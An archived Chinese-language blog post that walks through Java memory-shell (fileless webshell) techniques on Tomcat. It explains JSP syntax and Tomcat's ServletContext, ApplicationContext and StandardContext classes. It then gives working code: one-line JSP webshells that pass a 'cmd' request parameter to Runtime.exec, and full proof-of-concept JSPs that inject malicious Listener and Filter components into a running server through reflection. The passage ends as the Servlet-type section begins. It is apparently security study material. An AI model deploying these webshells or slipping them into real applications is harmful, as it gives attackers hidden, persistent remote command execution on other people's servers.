---
title: java内存马学习
author: Sherlock
blog_name: Sherlock
blog_url: https://cina666.github.io/
source_url: https://cina666.github.io/2025/05/06/java%E5%86%85%E5%AD%98%E9%A9%AC%E5%AD%A6%E4%B9%A0
published_at: '2025-05-06'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- 智商不够
- 勤勉来凑
- 眼神不太好
summary: 基础知识Java内存马系列-01-基础内容学习 JSP在正式学习内存马之前，我们先来简单了解一下jsp JSP环境搭建根据网上一位师傅的文章进行搭建的：Servlet 项目搭建 JSP的语法脚本程序脚本程序可以包含任意量的Java语句、变量、方法或表达式，只要它们在脚本语言中是有效的。脚本程序的格式如下
  1<% 代码片...
license: 版权归原作者所有
content_hash: sha256:dd6eb285a21a7c707f6d9d9be6d219deeeb5350dcd58a9a4630c213c744a2d7e
---

> **原文标题**：java内存马学习
> **作者 / 博客**：Sherlock（[Sherlock](https://cina666.github.io/)）
> **原文链接**：<https://cina666.github.io/2025/05/06/java%E5%86%85%E5%AD%98%E9%A9%AC%E5%AD%A6%E4%B9%A0>
> **发布日期**：2025-05-06 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 基础知识

[Java内存马系列-01-基础内容学习](https://drun1baby.top/2022/08/19/Java%E5%86%85%E5%AD%98%E9%A9%AC%E7%B3%BB%E5%88%97-01-%E5%9F%BA%E7%A1%80%E5%86%85%E5%AE%B9%E5%AD%A6%E4%B9%A0/)

# JSP

在正式学习内存马之前，我们先来简单了解一下jsp

## JSP环境搭建

根据网上一位师傅的文章进行搭建的：[Servlet 项目搭建](https://drun1baby.github.io/2022/08/22/Servlet-%E9%A1%B9%E7%9B%AE%E6%90%AD%E5%BB%BA/)

## JSP的语法

### 脚本程序

脚本程序可以包含任意量的Java语句、变量、方法或表达式，只要它们在脚本语言中是有效的。脚本程序的格式如下

```jsp
<% 代码片段 %>
```

其等价于下面的XML语句

```
<jsp:scriptlet>
   代码片段
</jsp:scriptlet>
```

下面是使用示例

```jsp
<%@ page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" %>
<!DOCTYPE html>
<html>
<head>
  <title>JSP - Hello World</title>
</head>
<body>
<h1><%= "Hello World!" %></h1>
<br/>
<h2>Hello World!!!</h2>
<% out.println("GoodBye!"); %>
</body>
</html>
```

![image-20250508202903245](./images/01.webp)

### JSP声明

一个声明语句可以声明一个或多个变量、方法，供后面的Java代码使用。JSP声明语句格式如下

```
<%! 声明  %>
```

同样等价于下面的XML语句

```
<jsp:declaration>
   代码片段
</jsp:declaration>
```

下面是使用示例

```jsp
<html>
<body>
<h2>Hello World!!!</h2>
<%! String s= "GoodBye!"; %>
<% out.println(s); %>
</body>
</html>
```

### JSP表达式

如果JSP表达式中为一个对象，则会自动调用其`toString()`方法。格式如下，注意表达式后没有`;`

```
<%= 表达式  %>
```

等价于下面的XML表达式

```
<jsp:expression>
   表达式
</jsp:expression>
```

下面是使用示例

```jsp
<html>
<body>
<h2>Hello World!!!</h2>
<p>
<% String name = "Sherlock"; %>
username:<%=name%>
</p>
</body>
</html>
```

![image-20250508203327421](./images/02.webp)

### JSP指令

JSP指令用来设置与整个JSP页面相关的属性。下面有三种JSP指令

| 指令 | 描述 |
| --- | --- |
| <%@ page … %> | 定义页面的依赖属性，比如脚本语言、error页面、缓存需求等等 |
| <%@ include … %> | 包含其他文件 |
| <%@ taglib … %> | 引入标签库的定义，可以是自定义标签 |

比如我们能通过page指令来设置jsp页面的编码格式：`<%@ page language="java" contentType="text/html; charset=UTF-8" pageEncoding="UTF-8"%>`

```jsp
 <%@ page language="java" contentType="text/html; charset=UTF-8" pageEncoding="UTF-8"%>
<html>
<body>
<h2>Hello World!!!</h2>
<p>
<% String name = "枫"; %>
用户名：<%=name%>
</p>
</body>
</html>
```

### JSP注释

格式如下

```
<%-- 注释内容 --%>
```

## JSP内置对象

JSP有九大内置对象，他们能够在客户端和服务器端交互的过程中分别完成不同的功能。其特点如下

- 由 JSP 规范提供，不用编写者实例化
- 通过 Web 容器实现和管理
- 所有 JSP 页面均可使用
- 只有在脚本元素的表达式或代码段中才能使用

| 对象 | 类型 | 描述 |
| --- | --- | --- |
| request | javax.servlet.http.HttpServletRequest | 获取用户请求信息 |
| response | javax.servlet.http.HttpServletResponse | 响应客户端请求，并将处理信息返回到客户端 |
| response | javax.servlet.jsp.JspWriter | 输出内容到 HTML 中 |
| session | javax.servlet.http.HttpSession | 用来保存用户信息 |
| application | javax.servlet.ServletContext | 所有用户共享信息 |
| config | javax.servlet.ServletConfig | 这是一个 Servlet 配置对象，用于 Servlet 和页面的初始化参数 |
| pageContext | javax.servlet.jsp.PageContext | JSP 的页面容器，用于访问 page、request、application 和 session 的属性 |
| page | javax.servlet.jsp.HttpJspPage | 类似于 Java 类的 this 关键字，表示当前 JSP 页面 |
| exception | java.lang.Throwable | 该对象用于处理 JSP 文件执行时发生的错误和异常；只有在 JSP 页面的 page 指令中指定 isErrorPage 的取值 true 时，才可以在本页面使用 exception 对象 |

# JSP木马

我们先来看看传统的JSP木马是如何实现的

```jsp
<% Runtime.getRuntime().exec(request.getParameter("cmd"));%>
```

上面是最简单的一句话木马，没有回显，适合用来反弹shell。下面是一个带回显的JSP木马

```jsp
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<% if(request.getParameter("cmd")!=null){
    java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream();

    BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(in));
    String line;
    PrintWriter printWriter = response.getWriter();
    printWriter.write("<pre>");
    while ((line = bufferedReader.readLine()) != null){
        printWriter.println(line);
    }
    printWriter.write("</pre>");

}
%>
```

传统的JSP木马特征性强，且需要文件落地，容易被查杀。因此现在出现了内存马技术。Java内存马又称”无文件马”，相较于传统的JSP木马，其最大的特点就是无文件落地，存在于内存之中，隐蔽性强。

Java内存马按照实现原理大致可以分为如下两种

- 利用Java Web组件：动态添加恶意组件，如Servlet、Filter、Listener等。在Spring框架下就是Controller、Intercepter。
- 修改字节码：利用Java的Instrument机制，动态注入Agent，在Java内存中动态修改字节码，在HTTP请求执行路径中的类中添加恶意代码，可以实现根据请求的参数执行任意代码。

# Tomcat 中的三个 Context 的理解

## Context

context是上下文的意思，在java中经常能看到这个东西。那么到底是什么意思呢？

根据yzddmr6师傅的理解，如果把某次请求比作电影中的事件，那么context就相当于事件发生的背景。例如一部电影中的某个镜头中，张三大喊“奥利给”，但是只看这一个镜头我们不知道到底发生了什么，张三是谁，为什么要喊“奥利给”。所以就需要交代当时事情发生的背景。张三是吃饭前喊的奥利给？还是吃饭后喊的奥利给？因为对于同一件事情：张三喊奥利给这件事，发生的背景不同意义可能是不同的。吃饭前喊奥利给可能是饿了的意思，吃饭后喊奥利给可能是说吃饱了的意思。

在WEB请求中也如此，在一次request请求发生时，背景，也就是context会记录当时的情形：当前WEB容器中有几个filter，有什么servlet，有什么listener，请求的参数，请求的路径，有没有什么全局的参数等等。

## ServletContext

Servlet规范中规定了一个ServletContext接口，其用来保存一个Web应用中所有Servlet的上下文信息，可以通过ServletContext来对某个Web应用的资源进行访问和操作。其在Java中的具体实现是`javax.servlet.ServletContext`接口

```java
package javax.servlet;

import java.io.InputStream;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.Enumeration;
import java.util.EventListener;
import java.util.Map;
import java.util.Set;
import javax.servlet.ServletRegistration.Dynamic;
import javax.servlet.descriptor.JspConfigDescriptor;

public interface ServletContext {
    String TEMPDIR = "javax.servlet.context.tempdir";

    String getContextPath();
    ServletContext getContext(String var1);
    int getMajorVersion();
    int getMinorVersion();
    int getEffectiveMajorVersion();
    int getEffectiveMinorVersion();
    String getMimeType(String var1);
    Set getResourcePaths(String var1);
    URL getResource(String var1) throws MalformedURLException;
    InputStream getResourceAsStream(String var1);
    RequestDispatcher getRequestDispatcher(String var1);
    RequestDispatcher getNamedDispatcher(String var1);
    /** @deprecated */
    Servlet getServlet(String var1) throws ServletException;
    /** @deprecated */
    Enumeration getServlets();
    /** @deprecated */
    Enumeration getServletNames();
    void log(String var1);
    /** @deprecated */
    void log(Exception var1, String var2);
    void log(String var1, Throwable var2);
    String getRealPath(String var1);
    String getServerInfo();
    String getInitParameter(String var1);
    Enumeration getInitParameterNames();
    boolean setInitParameter(String var1, String var2);
    Object getAttribute(String var1);
    Enumeration getAttributeNames();

    void setAttribute(String var1, Object var2);

    void removeAttribute(String var1);

    String getServletContextName();

    Dynamic addServlet(String var1, String var2);

    Dynamic addServlet(String var1, Servlet var2);

    Dynamic addServlet(String var1, Class var2);

     extends Servlet> T createServlet(Classvar1) throws ServletException;

    ServletRegistration getServletRegistration(String var1);

    Map ? extends ServletRegistration> getServletRegistrations();

    javax.servlet.FilterRegistration.Dynamic addFilter(String var1, String var2);

    javax.servlet.FilterRegistration.Dynamic addFilter(String var1, Filter var2);

    javax.servlet.FilterRegistration.Dynamic addFilter(String var1, Class var2);

     extends Filter> T createFilter(Classvar1) throws ServletException;
    FilterRegistration getFilterRegistration(String var1);
    Map ? extends FilterRegistration> getFilterRegistrations();
    SessionCookieConfig getSessionCookieConfig();
    void setSessionTrackingModes(Setvar1);

    Set getDefaultSessionTrackingModes();

    Set getEffectiveSessionTrackingModes();

    void addListener(String var1);
     extends EventListener> void addListener(T var1);

    void addListener(Class var1);
     extends EventListener> T createListener(Classvar1) throws ServletException;
    JspConfigDescriptor getJspConfigDescriptor();
    ClassLoader getClassLoader();
    void declareRoles(String... var1);
}
```

可以看到ServletContext接口中定义了很多操作，能对Servlet中的各种资源进行访问、添加、删除等

## ApplicationContext

在Tomcat中，ServletContext接口的具体实现就是ApplicationContext类，其实现了ServletContext接口中定义的一些方法

![image-20250508205954325](./images/03.webp)

Tomcat这里使用了[门面模式](https://www.runoob.com/w3cnote/facade-pattern-3.html)，对`ApplicationContext`类进行了封装，我们调用`getServletContext()`方法获得的其实是`ApplicationContextFacade`类

```java
public ApplicationContextFacade(ApplicationContext context) {
        super();
        this.context = context;

        classCache = new HashMap<>();
        objectCache = new ConcurrentHashMap<>();
        initClassCache();
    }
```

`ApplicationContextFacade`类方法中都会调用this.context相应的方法，因此最终调用的还是`ApplicationContext`类的方法

## StandardContext

`org.apache.catalina.core.StandardContext`是子容器`Context`的标准实现类，其中包含了对Context子容器中资源的各种操作。四种子容器都有其对应的标准实现如下

![img](./images/04.webp)

而在ApplicationContext类中，对资源的各种操作实际上是调用了StandardContext中的方法

![image-20250508214526387](./images/05.webp)

## 总结

我们可以用一张图来表示各Context的关系

![image-20250508214641745](https://cina666.github.io/2025/05/06/source/imgs/${fiilname}/image-20250508214641745.png)

ServletContext接口的实现类为ApplicationContext类和ApplicationContextFacade类，其中ApplicationContextFacade是对ApplicationContext类的包装。我们对Context容器中各种资源进行操作时，最终调用的还是StandardContext中的方法，因此StandardContext是Tomcat中负责与底层交互的Context

# Tomcat内存马

Tomcat内存马大致可以分为三类，分别是Listener型、Filter型、Servlet型。Tomcat内存马的核心原理就是动态地将恶意组件添加到正在运行的Tomcat服务器中

而这一技术的实现有赖于官方对Servlet3.0的升级，Servlet在3.0版本之后能够支持动态注册组件。而Tomcat直到7.x才支持Servlet3.0，因此通过动态添加恶意组件注入内存马的方式适合Tomcat7.x及以上

## Listener型

根据以上思路，我们的目标就是在服务器中动态注册一个恶意的Listener。而Listener根据事件源的不同，大致可以分为如下几种

- ServletContextListener：对Servlet上下文的创建和销毁进行监听； ServletContextAttributeListener：监听 Servlet 上下文属性的添加、删除和替换；
- HttpSessionListener：对 Session 对象中属性的添加、删除和替换进行监听
- ServletRequestListener：对请求对象的初始化和销毁进行监听； ServletRequestAttributeListener：对请求对象属性的添加、删除和替换进行监听
- HttpSessionListener：对 Session 的创建和销毁进行监听。Session 的销毁有两种情况，一个中 Session 超时，还有一种是通过调用 Session 对象的 invalidate() 方法使 session 失效

很明显，ServletRequestListener是最适合用来作为内存马的。因为ServletRequestListener是用来监听ServletRequest对象的，当我们访问任意资源时，都会触发`ServletRequestListener#requestInitialized()`方法。下面是一个恶意的Listener

```java
package Listener;

import javax.servlet.ServletRequestEvent;
import javax.servlet.ServletRequestListener;
import javax.servlet.annotation.WebListener;
import javax.servlet.http.HttpServletRequest;
import java.io.IOException;

@WebListener
public class Shell_Listener implements ServletRequestListener{
    @Override
    public void requestInitialized(ServletRequestEvent sre) {
        HttpServletRequest request = (HttpServletRequest) sre.getServletRequest();
        String cmd = request.getParameter("cmd");
        if (cmd != null) {
            try {
                Runtime.getRuntime().exec(cmd);
            } catch (IOException e) {
                e.printStackTrace();
            } catch (NullPointerException n) {
                n.printStackTrace();
            }
        }
    }
}
```

访问任意路由都可进行恶意的get传参执行弹计算器

![image-20250509195206532](./images/06.webp)

接下来就是要看如何把该恶意的Listener动态注册进服务器了，所以我们需要分析一下Listener的创建过程

### 创建过程

先下一个断点，再进行调试，调用栈如下所示

```
requestInitialized:13, Shell_Listener (Listener)
fireRequestInitEvent:5157, StandardContext (org.apache.catalina.core)
invoke:116, StandardHostValve (org.apache.catalina.core)
invoke:93, ErrorReportValve (org.apache.catalina.valves)
invoke:660, AbstractAccessLogValve (org.apache.catalina.valves)
invoke:74, StandardEngineValve (org.apache.catalina.core)
service:346, CoyoteAdapter (org.apache.catalina.connector)
service:388, Http11Processor (org.apache.coyote.http11)
process:63, AbstractProcessorLight (org.apache.coyote)
process:936, AbstractProtocol$ConnectionHandler (org.apache.coyote)
doRun:1791, NioEndpoint$SocketProcessor (org.apache.tomcat.util.net)
run:52, SocketProcessorBase (org.apache.tomcat.util.net)
runWorker:1190, ThreadPoolExecutor (org.apache.tomcat.util.threads)
run:659, ThreadPoolExecutor$Worker (org.apache.tomcat.util.threads)
run:63, TaskThread$WrappingRunnable (org.apache.tomcat.util.threads)
run:748, Thread (java.lang)
```

我们一步步往上看，首先是`StandardContext#fireRequestInitEvent`调用了我们的Listener，我们跟进看一手

```java
public boolean fireRequestInitEvent(ServletRequest request) {

    Object instances[] = getApplicationEventListeners();

    if ((instances != null) && (instances.length > 0)) {

        ServletRequestEvent event =
                new ServletRequestEvent(getServletContext(), request);

        for (int i = 0; i < instances.length; i++) {
            if (instances[i] == null)
                continue;
            if (!(instances[i] instanceof ServletRequestListener))
                continue;
            ServletRequestListener listener =
                (ServletRequestListener) instances[i];

            try {
                listener.requestInitialized(event);
            } catch (Throwable t) {
                ExceptionUtils.handleThrowable(t);
                getLogger().error(sm.getString(
                        "standardContext.requestListener.requestInit",
                        instances[i].getClass().getName()), t);
                request.setAttribute(RequestDispatcher.ERROR_EXCEPTION, t);
                return false;
            }
        }
    }
    return true;
}
```

关键代码有两处，首先通过`getApplicationEventListeners()`获取一个Listener数组

![image-20250509201456735](./images/07.webp)

再跟进applicationEventListenersList发现Listener是存储在*`applicationEventListenersList`*属性中的

![image-20250509201618402](./images/08.webp)

并且我们可以通过`StandardContext#addApplicationEventListener()`方法来添加Listener

```java
public void addApplicationEventListener(Object listener) {
        applicationEventListenersList.add(listener);
    }
```

第二处就是遍历数组调用`listener.requestInitialized(event)`方法触发Listener

### 获取StandardContext类

继续往上走，在调用`StandardContext#fireRequestInitEvent`方法之前我们需要先创建一个StandardContext对象，看堆栈是在`StandardHostValve#invoke`中，可以看到其通过request对象来获取`StandardContext`类

![image-20250509202014309](./images/09.webp)

同样地，由于JSP内置了request对象，我们也可以使用同样的方式来获取

```jsp
<%
    Field reqF = request.getClass().getDeclaredField("request");
    reqF.setAccessible(true);
    Request req = (Request) reqF.get(request);
    StandardContext context = (StandardContext) req.getContext();
%>
```

还有另一种获取方式如下

```jsp
<%
	WebappClassLoaderBase webappClassLoaderBase = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
    StandardContext standardContext = (StandardContext) webappClassLoaderBase.getResources().getContext();
%>
```

而恶意的Listener如下

```jsp
<%!
    public class Shell_Listener implements ServletRequestListener {

        public void requestInitialized(ServletRequestEvent sre) {
            HttpServletRequest request = (HttpServletRequest) sre.getServletRequest();
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                try {
                    Runtime.getRuntime().exec(cmd);
                } catch (IOException e) {
                    e.printStackTrace();
                } catch (NullPointerException n) {
                    n.printStackTrace();
                }
            }
        }

        public void requestDestroyed(ServletRequestEvent sre) {
        }
    }
%>
```

最后添加该Listener

```jsp
<%
	Shell_Listener shell_Listener = new Shell_Listener();
    context.addApplicationEventListener(shell_Listener);
%>
```

### 完整poc

从上述分析我们就可以总结出来实现Listener木马的步骤如下：

- 首先我们需要先获取一个StandardContext类
- 接着我们需要写一个恶意的Listener
- 最后我们要把该Listener添加进去

所以完整的poc如下

```jsp
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="java.io.IOException" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="org.apache.catalina.connector.Request" %>

<%!
    public class Shell_Listener implements ServletRequestListener {

        public void requestInitialized(ServletRequestEvent sre) {
            HttpServletRequest request = (HttpServletRequest) sre.getServletRequest();
           String cmd = request.getParameter("cmd");
           if (cmd != null) {
               try {
                   Runtime.getRuntime().exec(cmd);
               } catch (IOException e) {
                   e.printStackTrace();
               } catch (NullPointerException n) {
                   n.printStackTrace();
               }
            }
        }

        public void requestDestroyed(ServletRequestEvent sre) {
        }
    }
%>
<%
    Field reqF = request.getClass().getDeclaredField("request");
    reqF.setAccessible(true);
    Request req = (Request) reqF.get(request);
    StandardContext context = (StandardContext) req.getContext();

    Shell_Listener shell_Listener = new Shell_Listener();
    context.addApplicationEventListener(shell_Listener);
%>
```

我们测试一手，先访问Listener.jsp页面，让其代码进行加载

![image-20250509203314295](./images/10.webp)

此时Tomcat已经添加了我们恶意的Listener，访问任意路由即可触发

![image-20250509203415250](./images/11.webp)

## Filter型

仿照Listener型内存马的实现思路，我们同样能实现Filter型内存马

当多个 Filter 同时存在的时候，组成了 Filter 链。Web 服务器根据 Filter 在 web.xml 文件中的注册顺序，决定先调用哪个 Filter。当第一个 Filter 的 doFilter 方法被调用时，web服务器会创建一个代表 Filter 链的 FilterChain 对象传递给该方法，通过判断 FilterChain 中是否还有 Filter 决定后面是否还调用 Filter

![image-20250509210106908](./images/12.webp)

我们先写一个恶意的Filter

```java
package Filter;

import javax.servlet.*;
import javax.servlet.annotation.WebFilter;
import java.io.IOException;

@WebFilter("/*")
public class Shell_Filter implements Filter {
    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
        String cmd = request.getParameter("cmd");
        if (cmd != null) {
            try {
                Runtime.getRuntime().exec(cmd);
            } catch (IOException e) {
                e.printStackTrace();
            } catch (NullPointerException n) {
                n.printStackTrace();
            }
        }
        chain.doFilter(request, response);
    }
}
```

测试，成功弹出计算器

![image-20250509210440779](./images/13.webp)

那么我们接下来一样是要看下它的创建过程

### Filter调用分析

打上断点，调用栈如下：

```
doFilter:11, Shell_Filter (Filter)
internalDoFilter:168, ApplicationFilterChain (org.apache.catalina.core)
doFilter:144, ApplicationFilterChain (org.apache.catalina.core)
invoke:168, StandardWrapperValve (org.apache.catalina.core)
invoke:90, StandardContextValve (org.apache.catalina.core)
invoke:482, AuthenticatorBase (org.apache.catalina.authenticator)
invoke:130, StandardHostValve (org.apache.catalina.core)
invoke:93, ErrorReportValve (org.apache.catalina.valves)
invoke:660, AbstractAccessLogValve (org.apache.catalina.valves)
invoke:74, StandardEngineValve (org.apache.catalina.core)
service:346, CoyoteAdapter (org.apache.catalina.connector)
service:388, Http11Processor (org.apache.coyote.http11)
process:63, AbstractProcessorLight (org.apache.coyote)
process:936, AbstractProtocol$ConnectionHandler (org.apache.coyote)
doRun:1791, NioEndpoint$SocketProcessor (org.apache.tomcat.util.net)
run:52, SocketProcessorBase (org.apache.tomcat.util.net)
runWorker:1190, ThreadPoolExecutor (org.apache.tomcat.util.threads)
run:659, ThreadPoolExecutor$Worker (org.apache.tomcat.util.threads)
run:63, TaskThread$WrappingRunnable (org.apache.tomcat.util.threads)
run:748, Thread (java.lang)
```

跟进`ApplicationFilterChain#internalDoFilter`

```java
private void internalDoFilter(ServletRequest request,
                                  ServletResponse response)
        throws IOException, ServletException {

        // Call the next filter if there is one
        if (pos < n) {
            ApplicationFilterConfig filterConfig = filters[pos++];
            try {
                Filter filter = filterConfig.getFilter();

                if (request.isAsyncSupported() && "false".equalsIgnoreCase(
                        filterConfig.getFilterDef().getAsyncSupported())) {
                    request.setAttribute(Globals.ASYNC_SUPPORTED_ATTR, Boolean.FALSE);
                }
                if( Globals.IS_SECURITY_ENABLED ) {
                    final ServletRequest req = request;
                    final ServletResponse res = response;
                    Principal principal =
                        ((HttpServletRequest) req).getUserPrincipal();

                    Object[] args = new Object[]{req, res, this};
                    SecurityUtil.doAsPrivilege ("doFilter", filter, classType, args, principal);
                } else {
                    filter.doFilter(request, response, this);
                }
            }
...
    }
```

在该函数里面调用了doFilter方法，而filter是通过`filterConfig.getFilter()`获得的，filterConfig是通过`ApplicationFilterConfig filterConfig = filters[pos++];`获取到的

一个filterConfig对应一个Filter，用于存储Filter的上下文信息。这里的*`filters`*属性是一个ApplicationFilterConfig数组

所以我们要看*`ApplicationFilterChain.filters`*数组是怎么获取到的，其定义如下

```java
private ApplicationFilterConfig[] filters = new ApplicationFilterConfig[0];
```

跟一下，是在`ApplicationFilterChain#addFilter`函数中进行的赋值

```java
void addFilter(ApplicationFilterConfig filterConfig) {

    // Prevent the same filter being added multiple times
    for(ApplicationFilterConfig filter:filters)
        if(filter==filterConfig)
            return;

    if (n == filters.length) {
        ApplicationFilterConfig[] newFilters =
            new ApplicationFilterConfig[n + INCREMENT];
        System.arraycopy(filters, 0, newFilters, 0, n);
        filters = newFilters;
    }
    filters[n++] = filterConfig;

}
```

查找该函数的用法，在`ApplicationFilterChain#createFilterChain`中初始化了一个ApplicationFilterChain类

```java
public static ApplicationFilterChain createFilterChain(ServletRequest request,
            Wrapper wrapper, Servlet servlet) {

        ...
        // Request dispatcher in use
        filterChain = new ApplicationFilterChain();

        filterChain.setServlet(servlet);
        filterChain.setServletSupportsAsync(wrapper.isAsyncSupported());

        // Acquire the filter mappings for this Context
        StandardContext context = (StandardContext) wrapper.getParent();
        FilterMap filterMaps[] = context.findFilterMaps();

        ...

        String servletName = wrapper.getName();

        // Add the relevant path-mapped filters to this filter chain
        for (FilterMap filterMap : filterMaps) {

            ...
            ApplicationFilterConfig filterConfig = (ApplicationFilterConfig)
                    context.findFilterConfig(filterMap.getFilterName());
            ...

            filterChain.addFilter(filterConfig);
        }

        ...

        // Return the completed filter chain
        return filterChain;
    }
```

而该函数的调用就在在`StandardWrapperValve#invoke()`方法中，位于调用栈里面

分析一波createFilterChain函数，能够清晰地看到filterChain对象的创建过程

1. 首先通过`filterChain = new ApplicationFilterChain()`创建一个空的filterChain对象
2. 然后通过`wrapper.getParent()`函数来获取`StandardContext`对象
3. 接着获取`StandardContext`中的`FilterMaps`对象，`FilterMaps`对象中存储的是各Filter的名称路径等信息
4. 最后根据Filter的名称，在`StandardContext`中获取`FilterConfig`
5. 通过`filterChain.addFilter(filterConfig)`将一个`filterConfig`添加到`filterChain`中

上述步骤中filterConfig是通过`(ApplicationFilterConfig)context.findFilterConfig(filterMaps[i].getFilterName());`

获取到的，跟进findFilterConfig方法

```java
public FilterConfig findFilterConfig(String name) {
    return (filterConfigs.get(name));
}
```

是从`StandardContext`的属性`filterConfigs`中获取到的`filterConfig`

filterConfigs的定义如下

![image-20250510163622713](./images/14.webp)

看手ApplicationFilterConfig类是如何构建的，下面写内存马的时候会用到

![image-20250510163719640](./images/15.webp)

### FilterConfigs、FilterDefs和FilterMaps

跟进到createFilterChain函数中，我们能看到此时的上下文对象`StandardContext`实际上是包含了这三者的

![image-20250510162542808](./images/16.webp)

其中filterConfigs包含了当前的上下文信息`StandardContext`、以及`filterDef`等信息

![image-20250510162642579](./images/17.webp)

在这其中`filterDef`存放了filter的定义，包括filterClass、filterName等信息。对应的其实就是web.xml中的`<filter>`标签

![image-20250510162805134](./images/18.webp)

```xml
<filter>
    <filter-name></filter-name>
    <filter-class></filter-class>
</filter>
```

filterDef必要的属性为`filter`、`filterClass`以及`filterName`

`filterDefs`是一个HashMap，以键值对的形式存储`filterDef`

![image-20250510163052563](./images/19.webp)

\

`filterMaps`中以array的形式存放各filter的路径映射信息，其对应的是web.xml中的`<filter-mapping>`标签

![image-20250510163134033](./images/20.webp)

```xml
<filter-mapping>
    <filter-name></filter-name>
    <url-pattern></url-pattern>
</filter-mapping>
```

filterMaps必要的属性为`dispatcherMapping`、`filterName`、`urlPatterns`

于是下面的工作就是构造含有恶意filter的FilterMaps和FilterConfig对象，并将FilterConfig添加到filter链中了。

### 动态注册Filter

经过上面的分析，我们可以总结出动态添加恶意Filter的思路

1. 获取StandardContext对象
2. 创建恶意Filter
3. 使用FilterDef对Filter进行封装，并添加必要的属性
4. 创建filterMap类，并将路径和Filtername绑定，然后将其添加到filterMaps中
5. 使用ApplicationFilterConfig封装filterDef，然后将其添加到filterConfigs中

#### 获取StandardContext对象

StandardContext对象主要用来管理Web应用的一些全局资源，如Session、Cookie、Servlet等。因此我们有很多方法来获取StandardContext对象。

Tomcat在启动时会为每个Context都创建个ServletContext对象，来表示一个Context，从而可以将ServletContext转化为StandardContext。

```java
//获取ApplicationContextFacade类
ServletContext servletContext = request.getSession().getServletContext();

//反射获取ApplicationContextFacade类属性context为ApplicationContext类
Field appContextField = servletContext.getClass().getDeclaredField("context");
appContextField.setAccessible(true);
ApplicationContext applicationContext = (ApplicationContext) appContextField.get(servletContext);

//反射获取ApplicationContext类属性context为StandardContext类
Field standardContextField = applicationContext.getClass().getDeclaredField("context");
standardContextField.setAccessible(true);
StandardContext standardContext = (StandardContext) standardContextField.get(applicationContext);
```

#### 创建恶意Filter

```java
public class Shell_Filter implements Filter {

    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
        String cmd=request.getParameter("cmd");
        try {
            Runtime.getRuntime().exec(cmd);
        } catch (IOException e) {
            e.printStackTrace();
        }catch (NullPointerException n){
            n.printStackTrace();
        }
    }
}
```

#### 使用FilterDef封装filter

```java
//filter名称
String name = "CommonFilter";
FilterDef filterDef = new FilterDef();
filterDef.setFilter(filter);
filterDef.setFilterName(name);
filterDef.setFilterClass(filter.getClass().getName());
standardContext.addFilterDef(filterDef);
```

#### 创建filterMap

filterMap用于filter和路径的绑定，即动态配置访问内存马的路由

```java
FilterMap filterMap = new FilterMap();
filterMap.addURLPattern("/*");
filterMap.setFilterName(name);
filterMap.setDispatcher(DispatcherType.REQUEST.name());
standardContext.addFilterMapBefore(filterMap);
```

#### 封装filterConfig及filterDef到filterConfigs

```java
Field Configs = standardContext.getClass().getDeclaredField("filterConfigs");
Configs.setAccessible(true);
Map filterConfigs = (Map) Configs.get(standardContext);

Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class,FilterDef.class);
constructor.setAccessible(true);
ApplicationFilterConfig filterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext,filterDef);
filterConfigs.put(name, filterConfig);
```

### 完整POC

```jsp
<%@ page import="java.io.IOException" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterDef" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterMap" %>
<%@ page import="java.lang.reflect.Constructor" %>
<%@ page import="org.apache.catalina.core.ApplicationFilterConfig" %>
<%@ page import="org.apache.catalina.Context" %>
<%@ page import="java.util.Map" %>
<%@ page contentType="text/html;charset=UTF-8" language="java" %>

<%
    ServletContext servletContext = request.getSession().getServletContext();
    Field appContextField = servletContext.getClass().getDeclaredField("context");
    appContextField.setAccessible(true);
    ApplicationContext applicationContext = (ApplicationContext) appContextField.get(servletContext);
    Field standardContextField = applicationContext.getClass().getDeclaredField("context");
    standardContextField.setAccessible(true);
    StandardContext standardContext = (StandardContext) standardContextField.get(applicationContext);
%>

<%! public class Shell_Filter implements Filter {
        public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                try {
                    Runtime.getRuntime().exec(cmd);
                } catch (IOException e) {
                    e.printStackTrace();
                } catch (NullPointerException n) {
                    n.printStackTrace();
                }
            }
            chain.doFilter(request, response);
        }
    }
%>

<%
    Shell_Filter filter = new Shell_Filter();
    String name = "CommonFilter";
    FilterDef filterDef = new FilterDef();
    filterDef.setFilter(filter);
    filterDef.setFilterName(name);
    filterDef.setFilterClass(filter.getClass().getName());
    standardContext.addFilterDef(filterDef);

    FilterMap filterMap = new FilterMap();
    filterMap.addURLPattern("/*");
    filterMap.setFilterName(name);
    filterMap.setDispatcher(DispatcherType.REQUEST.name());
    standardContext.addFilterMapBefore(filterMap);

    Field Configs = standardContext.getClass().getDeclaredField("filterConfigs");
    Configs.setAccessible(true);
    Map filterConfigs = (Map) Configs.get(standardContext);

    Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class,FilterDef.class);
    constructor.setAccessible(true);
    ApplicationFilterConfig filterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext,filterDef);
    filterConfigs.put(name, filterConfig);
%>
```

先访问jsp木马

![image-20250510164016432](./images/21.webp)

在任意路由进行测试，成功弹出计算器

![image-20250510164129082](./images/22.webp)

## Servlet型

首先要对Tomcat的架构有一定的了解

![image-20250512111732090](./images/23.webp)

同样，先来一个恶意的Servlet

```java
